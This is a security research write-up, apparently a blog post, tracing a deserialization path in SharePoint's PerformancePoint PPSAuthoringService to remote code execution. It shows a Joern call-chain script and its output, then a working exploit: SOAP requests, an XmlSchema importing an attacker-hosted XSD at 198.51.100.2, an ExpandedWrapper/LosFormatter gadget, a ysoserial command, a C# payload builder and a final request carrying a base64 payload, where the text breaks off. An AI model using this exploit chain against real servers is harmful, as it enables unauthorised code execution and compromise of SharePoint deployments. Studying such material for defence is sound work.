      s"${target.filename}:${target.lineNumber.getOrElse(-1)}"
  )
)
savedResultLines += ""

println(s"Starting getter methods: ${targets.size}")
targets.foreach(target =>
  println(
    s"  ${target.fullName} at " +
      s"${target.filename}:${target.lineNumber.getOrElse(-1)}"
  )
)

val initialAccessorEdges =
  targets.flatMap(accessorUseEdges)

println()
println(s"Getter-use methods inferred from the CPG: ${initialAccessorEdges.size}")
initialAccessorEdges.foreach(edge =>
  println(
    s"  [${edge.evidence}] ${edge.caller.fullName} at " +
      s"${edge.caller.filename}:${edge.caller.lineNumber.getOrElse(-1)}"
  )
)

def incomingEdges(target: Method): List[IncomingEdge] = {
  val resolved = resolvedIncomingEdges(target)
  val hierarchy = hierarchyDispatchEdges(target)

  val generic =
    hierarchy ++
      exactMethodRefEdges(target) ++
      interfaceForwarderBodyEdges(target) ++
      // Resolution can be partial: one call to a method may resolve while a
      // second valid call remains unresolved. Keep the strict qualified rules
      // additive and let the final deduplication prefer earlier resolved edges.
      staticQualifiedEdges(target) ++
      ownerQualifiedInstanceEdges(target) ++
      (
        if (targetKeys.contains(methodKey(target))) accessorUseEdges(target)
        else Nil
      )

  (resolved ++ generic)
    .distinctBy(edge =>
      (
        methodKey(edge.caller),
        edge.call.flatMap(_.lineNumber)
      )
    )
    .take(250)
}

val queue = mutable.Queue.empty[CallPath]
targets.foreach(target =>
  queue.enqueue(CallPath(List(target), Nil))
)

val found = mutable.LinkedHashSet.empty[String]
val bestExpandedDepth = mutable.Map.empty[String, Int]
val deadEnds = mutable.LinkedHashMap.empty[String, Method]

var candidate = 0
var examined = 0

val maxDepth = 30
val maxResults = 100
val maxExaminedPaths = 30000

while (
  queue.nonEmpty &&
  found.size < maxResults &&
  examined < maxExaminedPaths
) {
  val path = queue.dequeue()
  val target = path.head
  val depth = path.methods.size - 1
  val priorDepth = bestExpandedDepth.get(methodKey(target))

  examined += 1

  if (depth < maxDepth && priorDepth.forall(depth < _)) {
    bestExpandedDepth(methodKey(target)) = depth

    val edges = incomingEdges(target)

    if (edges.isEmpty) {
      deadEnds.getOrElseUpdate(methodKey(target), target)
    }

    edges.foreach { edge =>
      val caller = edge.caller

      if (!path.contains(caller)) {
        val nextPath =
          CallPath(
            methods = caller :: path.methods,
            edges = edge :: path.edges
          )

        if (isWebMethod(caller)) {
          val entryKey = methodKey(caller)

          if (!found.contains(entryKey)) {
            found += entryKey
            candidate += 1

            emitResult()
            emitResult("=" * 80)
            emitResult(s"  CANDIDATE #$candidate")
            emitResult("=" * 80)
            emitResult("  WEBMETHOD")
            emitResult(s"    ${caller.fullName}")
            emitResult(s"    ${caller.filename}:${caller.lineNumber.getOrElse(-1)}")

            emitResult()
            emitResult("  CALL CHAIN")

            nextPath.methods.zipWithIndex.foreach { case (method, index) =>
              emitResult(s"    ${method.fullName}")

              if (index < nextPath.edges.size) {
                val callEdge = nextPath.edges(index)
                val location =
                  callEdge.call match {
                    case Some(call) =>
                      s"${callEdge.caller.filename}:${call.lineNumber.getOrElse(-1)}"
                    case None =>
                      s"${callEdge.caller.filename}:${callEdge.caller.lineNumber.getOrElse(-1)}"
                  }

                emitResult(s"      [${callEdge.evidence}] $location")
                emitResult("    ↓")
              }
            }

            emitResult("=" * 80)
          }
        } else {
          queue.enqueue(nextPath)
        }
      }
    }
  }
}

emitResult()
emitResult(s"Examined $examined candidate path(s).")
emitResult(
  s"Found ${found.size} WebMethod candidate(s) reaching the starting getter."
)

if (found.isEmpty && initialAccessorEdges.nonEmpty) {
  println()
  println("Frontier diagnostics for getter-use methods:")

  initialAccessorEdges
    .map(_.caller)
    .distinctBy(methodKey)
    .foreach { frontier =>
      val owner = ownerType(frontier)
      val directParents = directParentsByType.getOrElse(owner, Nil)
      val allParents = transitiveSupertypes(owner)
      val expectedArguments =
        frontier.parameter.l.count(parameter => parameter.index > 0)

      println()
      println(s"  method: ${frontier.fullName}")
      println(s"  owner derived from method: $owner")
      println(
        s"  direct CPG parents: " +
          directParents.mkString("[", ", ", "]")
      )
      println(
        s"  transitive CPG parents: " +
          allParents.mkString("[", ", ", "]")
      )
      println(s"  expected explicit arguments: $expectedArguments")
      println("  CPG calls with the derived method name:")

      cpg.call
        .filter(call => call.name == frontier.name)
        .l
        .take(50)
        .foreach { call =>
          val explicitArguments =
            call.argument.l.count(argument => argument.argumentIndex > 0)

          println(
            s"    target=${call.methodFullName} " +
              s"args=$explicitArguments " +
              s"caller=${call.method.fullName} " +
              s"at ${call.method.filename}:${call.lineNumber.getOrElse(-1)}"
          )
        }
    }

  println()
  println("Terminal methods reached by the traversal:")
  deadEnds.values.take(100).foreach { method =>
    println(
      s"  ${method.fullName} at " +
        s"${method.filename}:${method.lineNumber.getOrElse(-1)}"
    )
  }
}

if (examined >= maxExaminedPaths) {
  emitResult(
    s"Stopped at maxExaminedPaths=$maxExaminedPaths. " +
      "Inspect the existing paths before increasing this limit."
  )
}

val resultsWriter =
  new PrintWriter(resultsFile, "UTF-8")

try {
  savedResultLines.foreach(line => resultsWriter.println(line))
} finally {
  resultsWriter.close()
}

println()
println(s"Saved flow results to: ${resultsFile.getAbsolutePath}")

}
```

After the execution I obtained this output with 30 candidates:

```swift
STARTING GETTER
  Microsoft.PerformancePoint.Scorecards.ExcelDataSet.get_DataTable:DataTable(Microsoft.PerformancePoint.Scorecards.ExcelDataSet) at PerformancePoint/Scorecards/ExcelDataSet.cs:41


================================================================================
  CANDIDATE #1
================================================================================
  WEBMETHOD
    Microsoft.PerformancePoint.Scorecards.WebServer.BIMonitoringAuthoringService.GetDatabaseNamesFromDataSource:System.String[](Microsoft.PerformancePoint.Scorecards.DataSource)
    PerformancePoint/Scorecards/WebServer/BIMonitoringAuthoringService.cs:411

  CALL CHAIN
    Microsoft.PerformancePoint.Scorecards.WebServer.BIMonitoringAuthoringService.GetDatabaseNamesFromDataSource:System.String[](Microsoft.PerformancePoint.Scorecards.DataSource)
      [hierarchy-dispatch] PerformancePoint/Scorecards/WebServer/BIMonitoringAuthoringService.cs:418
    ↓
    Microsoft.PerformancePoint.Scorecards.BIMonitoringServiceApplicationProxy.GetDatabaseNamesFromDataSource:System.String[](Microsoft.PerformancePoint.Scorecards.DataSource)
      [interface-forwarder-body] PerformancePoint/Scorecards/BIMonitoringServiceApplicationProxy.cs:486
    ↓
    Microsoft.PerformancePoint.Scorecards.BIMonitoringServiceApplication.GetDatabaseNamesFromDataSource:System.String[](Microsoft.PerformancePoint.Scorecards.DataSource)
      [owner-qualified-instance] PerformancePoint/Scorecards/BIMonitoringServiceApplication.cs:1066
    ↓
    Microsoft.PerformancePoint.Scorecards.Server.PmServer.GetDatabaseNamesFromDataSource:System.String[](Microsoft.PerformancePoint.Scorecards.DataSource)
      [hierarchy-dispatch] PerformancePoint/Scorecards/Server/PmServer.cs:1232
    ↓
    Microsoft.PerformancePoint.Scorecards.DataSourceRegistry.GetDataSource:Microsoft.PerformancePoint.Scorecards.IDataSourceProvider(Microsoft.PerformancePoint.Scorecards.DataSource)
      [hierarchy-dispatch] PerformancePoint/Scorecards/DataSourceRegistry.cs:27
    ↓
    Microsoft.PerformancePoint.Scorecards.DataSourceProviders.ExcelDataSourceProvider.SetDataSource:System.Void(Microsoft.PerformancePoint.Scorecards.DataSource)
      [hierarchy-dispatch] Microsoft/PerformancePoint/Scorecards/DataSourceProviders/ExcelDataSourceProvider.cs:40
    ↓
    Microsoft.PerformancePoint.Scorecards.ExcelDataSet.get_DataTable:DataTable(Microsoft.PerformancePoint.Scorecards.ExcelDataSet)
================================================================================

(...)
================================================================================
  CANDIDATE #30
================================================================================
  WEBMETHOD
    Microsoft.PerformancePoint.Scorecards.WebServer.BIMonitoringRenderingService.RenderWebPartContent:Microsoft.PerformancePoint.Scorecards.WebControls.AjaxRenderResultRecord(Microsoft.PerformancePoint.Scorecards.WebControls.AjaxRenderRequestRecord)
    PerformancePoint/Scorecards/WebServer/BIMonitoringRenderingService.cs:69

  CALL CHAIN
    Microsoft.PerformancePoint.Scorecards.WebServer.BIMonitoringRenderingService.RenderWebPartContent:Microsoft.PerformancePoint.Scorecards.WebControls.AjaxRenderResultRecord(Microsoft.PerformancePoint.Scorecards.WebControls.AjaxRenderRequestRecord)
      [hierarchy-dispatch] PerformancePoint/Scorecards/WebServer/BIMonitoringRenderingService.cs:80
    ↓
    Microsoft.PerformancePoint.Scorecards.WebControls.AjaxRenderRequest.Render:Microsoft.PerformancePoint.Scorecards.WebControls.AjaxRenderResultRecord()
      [hierarchy-dispatch] PerformancePoint/Scorecards/WebControls/AjaxRenderRequest.cs:399
    ↓
    Microsoft.PerformancePoint.Scorecards.WebControls.AjaxRenderRequest.CreateConsumer:Microsoft.PerformancePoint.Scorecards.ServerCommon.IClientConnectable()
      [hierarchy-dispatch] PerformancePoint/Scorecards/WebControls/AjaxRenderRequest.cs:159
    ↓
    Microsoft.PerformancePoint.Scorecards.WebControls.ClientWebPart.OnInitContent:System.Void()
      [hierarchy-dispatch] PerformancePoint/Scorecards/WebControls/ClientWebPart.cs:1290
    ↓
    Microsoft.PerformancePoint.Scorecards.WebControls.ClientWebPart.GetDataRequest:System.Void()
      [hierarchy-dispatch] PerformancePoint/Scorecards/WebControls/ClientWebPart.cs:1415
    ↓
    Microsoft.PerformancePoint.Scorecards.WebControls.TransformableBIDataProviderTransformer.GetData:System.Void(BIDataCallback)
      [hierarchy-dispatch] PerformancePoint/Scorecards/WebControls/TransformableBIDataProviderTransformer.cs:337
    ↓
    Microsoft.PerformancePoint.Scorecards.WebControls.ClientWebPart.GetResultData:System.Void(BIDataResultCallback,ReadOnlyCollection,System.Boolean)
      [hierarchy-dispatch] PerformancePoint/Scorecards/WebControls/ClientWebPart.cs:1351
    ↓
    Microsoft.PerformancePoint.Scorecards.WebControls.FilterWebPart.ProcessDataRequest:DataTable(DataTable,Microsoft.PerformancePoint.Scorecards.WebControls.BIDataRequest)
      [owner-qualified-instance] PerformancePoint/Scorecards/WebControls/FilterWebPart.cs:288
    ↓
    Microsoft.PerformancePoint.Scorecards.BIMonitoringServiceApplicationProxy.GetParameterMessageData:DataTable(Microsoft.PerformancePoint.Scorecards.RepositoryLocation,Microsoft.PerformancePoint.Scorecards.ParameterMessage,Microsoft.PerformancePoint.Scorecards.RepositoryLocation,Microsoft.PerformancePoint.Scorecards.ParameterMapping,Microsoft.PerformancePoint.Scorecards.WebPartContext)
      [interface-forwarder-body] PerformancePoint/Scorecards/BIMonitoringServiceApplicationProxy.cs:883
    ↓
    Microsoft.PerformancePoint.Scorecards.BIMonitoringServiceApplication.GetParameterMessageData:DataTable(Microsoft.PerformancePoint.Scorecards.RepositoryLocation,Microsoft.PerformancePoint.Scorecards.ParameterMessage,Microsoft.PerformancePoint.Scorecards.RepositoryLocation,Microsoft.PerformancePoint.Scorecards.ParameterMapping,Microsoft.PerformancePoint.Scorecards.WebPartContext)
      [owner-qualified-instance] PerformancePoint/Scorecards/BIMonitoringServiceApplication.cs:2223
    ↓
    Microsoft.PerformancePoint.Scorecards.Server.PmServer.GetParameterMessageData:DataTable(Microsoft.PerformancePoint.Scorecards.RepositoryLocation,Microsoft.PerformancePoint.Scorecards.ParameterMessage,Microsoft.PerformancePoint.Scorecards.RepositoryLocation,Microsoft.PerformancePoint.Scorecards.ParameterMapping,Microsoft.PerformancePoint.Scorecards.WebPartContext)
      [hierarchy-dispatch] PerformancePoint/Scorecards/Server/PmServer.cs:2355
    ↓
    Microsoft.PerformancePoint.Scorecards.Server.PmServer.GetParameterMessageDataInternal:DataTable(Microsoft.PerformancePoint.Scorecards.RepositoryLocation,Microsoft.PerformancePoint.Scorecards.DataSource,Microsoft.PerformancePoint.Scorecards.Server.Extensions.IParameterDataProvider,Microsoft.PerformancePoint.Scorecards.ParameterMessage,Microsoft.PerformancePoint.Scorecards.RepositoryLocation,Microsoft.PerformancePoint.Scorecards.ParameterMapping,Microsoft.PerformancePoint.Scorecards.WebPartContext)
      [hierarchy-dispatch] PerformancePoint/Scorecards/Server/PmServer.cs:2602
    ↓
    Microsoft.PerformancePoint.Scorecards.DataSourceRegistry.GetDataSource:Microsoft.PerformancePoint.Scorecards.IDataSourceProvider(Microsoft.PerformancePoint.Scorecards.DataSource)
      [hierarchy-dispatch] PerformancePoint/Scorecards/DataSourceRegistry.cs:27
    ↓
    Microsoft.PerformancePoint.Scorecards.DataSourceProviders.ExcelDataSourceProvider.SetDataSource:System.Void(Microsoft.PerformancePoint.Scorecards.DataSource)
      [hierarchy-dispatch] Microsoft/PerformancePoint/Scorecards/DataSourceProviders/ExcelDataSourceProvider.cs:40
    ↓
    Microsoft.PerformancePoint.Scorecards.ExcelDataSet.get_DataTable:DataTable(Microsoft.PerformancePoint.Scorecards.ExcelDataSet)
================================================================================

Examined 288 candidate path(s).
Found 30 WebMethod candidate(s) reaching the starting getter.
```

Then I started to check each potential chain to see if they were real. The first one, `GetDatabaseNamesFromDataSource` receives an string with a `DataSource`. If we follow the cascade of calls in Visual Studio we end reaching this point at `Microsoft/PerformancePoint/Scorecards/DataSourceRegistry.cs` where the `DataSourceProvider` is selected from the `SourceName`

```java
public static IDataSourceProvider GetDataSource(DataSource dataSource)
	{
		IDataSourceProvider dataSourceProvider = null;
		if (dataSource != null)
		{
			string sourceName = dataSource.SourceName;
			if (dataSourceConstructors.TryGetValue(sourceName, out var value))
			{
				dataSourceProvider = (IDataSourceProvider)value.Invoke(new object[0]);
				dataSourceProvider.SetDataSource(dataSource);
			}
		}
		return dataSourceProvider;
	}
```

`SourceName` is one of the `XMLElements` that can contain `DataSource` and is defined at `Microsoft/PerformancePoint/Scorecards/DataSource.cs`:

```
(...)
	[XmlElement]
	public virtual string CustomData
(...)
```

Next step is to identify the `SourceName` that would bring us `ExcelDataSetProvider` to continue the chain. In `Microsoft/PerformancePoint/Scorecards/DataSourceProviders/ExcelDataSourceProvider.cs` we find our answer:

```
(...)
	public override string GetId()
	{
		return "ExcelWorkbook";
	}
(...)
```

Now is time to find where this Webmethod is published. A good old greps do the job:

```swift
psyconauta@insulanova:~/Research/sharepoint|⇒  grep -r GetDatabaseNamesFromDataSource -B 1 | grep WebMethod -A1
Microsoft/PerformancePoint/Scorecards/WebServer/BIMonitoringAuthoringService.cs-	[WebMethod]
Microsoft/PerformancePoint/Scorecards/WebServer/BIMonitoringAuthoringService.cs:	public string[] GetDatabaseNamesFromDataSource(DataSource dataSource)


psyconauta@insulanova:~/Research/sharepoint|⇒  grep WebService Microsoft/PerformancePoint/Scorecards/WebServer/BIMonitoringAuthoringService.cs | grep Name
[WebService(Namespace = "https://www.microsoft.com/performancepoint/scorecards", Name = "PPSAuthoringService")]


psyconauta@insulanova:~/Research/sharepoint|⇒  grep -r PPSAuthoringService
Microsoft/PerformancePoint/Scorecards/ExportSPPerformancePointContent.cs:		string service = Helper.CombineUrls(siteCollectionUrl, "/_vti_bin/PPS/PPSAuthoringService.asmx");
Microsoft/PerformancePoint/Scorecards/WebServer/BIMonitoringAuthoringService.cs:[WebService(Namespace = "https://www.microsoft.com/performancepoint/scorecards", Name = "PPSAuthoringService")]
Microsoft/PerformancePoint/Scorecards/ImportSPPerformancePointContent.cs:		string service = Helper.CombineUrls(site.Url, "/_vti_bin/PPS/PPSAuthoringService.asmx");

```

Then we can grab the WSLD at `/_vti_bin/PPS/PPSAuthoringService.asmx?WSDL` and start with our dynamic analysis (Burp + DnSpyEx). First put an breakpoint at that `string sourceName = dataSource.SourceName` to see if we hit it.

![Breakpoint is hit](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/3776f7737e01c4fc.png)

The breakpoint is reached.

And throw the request:

```html
POST /_vti_bin/PPS/PPSAuthoringService.asmx HTTP/1.1
Host:  portal.lab.local
Content-Type: text/xml; charset=utf-8
Content-Length: 532
SOAPAction: "https://www.microsoft.com/performancepoint/scorecards/GetDatabaseNamesFromDataSource"

<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <GetDatabaseNamesFromDataSource xmlns="https://www.microsoft.com/performancepoint/scorecards">
      <dataSource SourceName="ExcelWorkbook" ReadOnly="false" >
        <CustomData>adepts.of0x.cc</CustomData>
      </dataSource>
    </GetDatabaseNamesFromDataSource>
  </soap:Body>
</soap:Envelope>
```

We did not hit the breakpoint and also got a ugly error:

```xml
<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema"><soap:Body><soap:Fault><faultcode>soap:Server</faultcode><faultstring>Server was unable to process request. ---&gt; The data source no longer exists or you do not have permissions to save it.  Additional details have been logged for your administrator.</faultstring><detail><BpmException xmlns="https://www.microsoft.com/performancepoint/scorecards"><ErrorCode>InvalidPermission</ErrorCode><EventLogged>True</EventLogged><Message>The data source no longer exists or you do not have permissions to save it.  Additional details have been logged for your administrator.</Message></BpmException></detail></soap:Fault></soap:Body></soap:Envelope>
```

After a bit of trial and error I identified that the `DataSource` also needs a valid `Location` value. It’s just a `FileRef` to an Item inside a List. You can use any (or create one) and then use it (later in the exploit I show the API calls to obtain that value):

```html
POST /_vti_bin/PPS/PPSAuthoringService.asmx HTTP/1.1
Host:  portal.lab.local
Content-Type: text/xml; charset=utf-8
Content-Length: 585
SOAPAction: "https://www.microsoft.com/performancepoint/scorecards/GetDatabaseNamesFromDataSource"

<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <GetDatabaseNamesFromDataSource xmlns="https://www.microsoft.com/performancepoint/scorecards">
      <dataSource SourceName="ExcelWorkbook" ReadOnly="false" >
        <CustomData>adepts.of0x.cc</CustomData>
		<Location ItemUrl="/Lists/test/1_.000" ></Location>
      </dataSource>
    </GetDatabaseNamesFromDataSource>
  </soap:Body>
</soap:Envelope>
```

This time we hit the breakpoint and we can see how `sourceName` has the right value (`ExcelWorkbook`).

![sourceName with the correct value](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/b70c45cdf795eaa4.png)

sourceName now is set to "ExcelWorkbook"

Time to build a payload using [this one as template](https://srcincite.io/blog/2020/07/20/sharepoint-and-pwn-remote-code-execution-against-sharepoint-server-abusing-dataset.html). In essence the idea is to have a `XmlSchema` that performs an `import` from a remote XSD hosted by the attacker and this external XSD contains the ExpandWrapper that would allow us to deserialize arbitrary content via `LosFormatter`. Then we need to gzip + base64 it to place it inside the `CustomData` field of our `DataSource`.

XmlSchema:

```xml
<xs:schema xmlns:xs="http://www.w3.org/2001/XMLSchema" xmlns:ioc="urn:pwnland"  targetNamespace="urn:whatever" xmlns="" elementFormDefault="qualified" id="somedataset" xmlns:msdata="urn:schemas-microsoft-com:xml-msdata">
    <xs:import namespace="urn:pwnland" schemaLocation="http://198.51.100.2:8000/pwned1337.xsd"/>
    <xs:element name="somedataset" msdata:IsDataSet="true" msdata:UseCurrentLocale="true">
        <xs:complexType>
            <xs:choice minOccurs="0" maxOccurs="unbounded">
                <xs:element name="Exp_x0020_Table">
                    <xs:complexType>
                        <xs:sequence>
                            <xs:element ref="ioc:pwn" minOccurs="0"/>
                        </xs:sequence>
                    </xs:complexType>
                </xs:element>
            </xs:choice>
        </xs:complexType>
    </xs:element>
</xs:schema>
```

XmlDiff (\`\` is a place holder):

```html
 <diffgr:diffgram xmlns:msdata="urn:schemas-microsoft-com:xml-msdata" xmlns:diffgr="urn:schemas-microsoft-com:xml-diffgram-v1" xmlns="urn:whatever" xmlns:ioc="urn:pwnland">
    <somedataset>
        <Exp_x0020_Table diffgr:id="Exp Table1" msdata:rowOrder="0" diffgr:hasChanges="inserted">
            <ioc:pwn xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema">
                <ioc:ExpandedWrapperOfLosFormatterObjectDataProvider xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" >
                    <ioc:ExpandedElement/>
                    <ioc:ProjectedProperty0>
                        <ioc:MethodName>Deserialize</ioc:MethodName>
                        <ioc:MethodParameters>
                            <ioc:anyType xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xsi:type="xsd:string">
                            
                            </ioc:anyType>
                        </ioc:MethodParameters>
                        <ioc:ObjectInstance xsi:type="ioc:LosFormatter"></ioc:ObjectInstance>
                    </ioc:ProjectedProperty0>
                </ioc:ExpandedWrapperOfLosFormatterObjectDataProvider>
            </ioc:pwn>
        </Exp_x0020_Table>
    </somedataset>
</diffgr:diffgram>
```

We replace the placeholder with the output of ysoserial (in this case, because is just a Prooof of Concepto we are going to just to save a whoam in a.txt):

```powershell
ysoserial.exe -g TypeConfuseDelegate -f LosFormatter -c "whoami > C:\Users\sp_web\AppData\pwned.txt"
```

Then I used this crappy C# that Codex gave me to built the final stage:

```java
using System;
using System.Data;
using System.IO;
using System.IO.Compression;
using System.Runtime.Serialization;
using System.Runtime.Serialization.Formatters.Binary;

class Program
{
    static void Main(string[] args)
    {
        if (args.Length < 3)
        {
            Console.WriteLine("Usage: program.exe <XmlSchema> <XmlDiffGram> <output>");
            return;
        }

        string xmlSchemaPath = args[0];
        string xmlDiffGramPath = args[1];
        string outputPath = args[2];

        string xmlSchema = File.ReadAllText(xmlSchemaPath);
        string xmlDiffGram = File.ReadAllText(xmlDiffGramPath);

        SerializationInfo info =
            new SerializationInfo(typeof(DataTable), new FormatterConverter());

        info.AddValue("DataTable.RemotingVersion", new Version(2, 0));
        info.AddValue("XmlSchema", xmlSchema);
        info.AddValue("XmlDiffGram", xmlDiffGram);

        BinaryFormatter bf = new BinaryFormatter();

        using (MemoryStream ms = new MemoryStream())
        {
            bf.Serialize(ms, CreateSerializableWrapper(info));

            byte[] serialized = ms.ToArray();

            using (MemoryStream compressed = new MemoryStream())
            {
                using (GZipStream gz =
                    new GZipStream(compressed, CompressionMode.Compress, true))
                {
                    gz.Write(serialized, 0, serialized.Length);
                }

                string result =
                    Convert.ToBase64String(compressed.ToArray());

                File.WriteAllText(outputPath, result);

                Console.WriteLine(
                    $"Wrote {result.Length} Base64 characters to {outputPath}");
            }
        }
    }

    static object CreateSerializableWrapper(SerializationInfo info)
    {
        return new DataTableSurrogate(info);
    }
}

[Serializable]
public class DataTableSurrogate : ISerializable
{
    private SerializationInfo _info;

    public DataTableSurrogate(SerializationInfo info)
    {
        _info = info;
    }

    protected DataTableSurrogate(
        SerializationInfo info,
        StreamingContext context)
    {
        _info = info;
    }

    public void GetObjectData(
        SerializationInfo info,
        StreamingContext context)
    {
        foreach (SerializationEntry entry in _info)
        {
            info.AddValue(entry.Name, entry.Value);
        }

        info.SetType(typeof(DataTable));
    }
}
```

Example:

```powershell
PS C:\Users\sp_setup\Desktop> C:\Users\sp_setup\source\repos\Exploit\Exploit\bin\Debug\Exploit.exe .\XmlSChema.xml .\XmlDiffGram.xml test2
Wrote 2700 Base64 characters to test2
PS C:\Users\sp_setup\Desktop> type test2
H4sIAAAAAAAEANVYSXPiSBau6qVmqnt6b<...>I1uZR1ucZGPzzaeRNY8SuPghufC5j923nxS09AkJ2b79KxzfbLdyf9seP/4HIWLwwuUVAAA=
```

Now let’s hosts the external XSD (in my case `pwned1337.xsd` as can be seen in the `XmlSchema`):

```xml
<xs:schema targetNamespace="urn:pwnland" xmlns="urn:whatever"
    xmlns:xs="http://www.w3.org/2001/XMLSchema"
    xmlns:msdata="urn:schemas-microsoft-com:xml-msdata" id="dataset">
    <xs:element name="pwn" msdata:DataType="System.Collections.Generic.List`1[[System.Data.Services.Internal.ExpandedWrapper`2[[System.Web.UI.LosFormatter, System.Web, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a],[System.Windows.Data.ObjectDataProvider, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35]], System.Data.Services, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089]]" type="xs:anyType"/>
</xs:schema>
```

Let’s fire it in Burp!

```html
POST /_vti_bin/PPS/PPSAuthoringService.asmx HTTP/1.1
Host:  portal.lab.local
Content-Type: text/xml; charset=utf-8
Content-Length: 3446
SOAPAction: "https://www.microsoft.com/performancepoint/scorecards/GetDatabaseNamesFromDataSource"

<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <GetDatabaseNamesFromDataSource xmlns="https://www.microsoft.com/performancepoint/scorecards">
      <dataSource SourceName="ExcelWorkbook" ReadOnly="false" >
        <CustomData>&lt;ExcelDataSet DataTable-CaseSensitive=&quot;false&quot; runat=&quot;server&quot;&gt;
&lt;CompressedDataTable&gt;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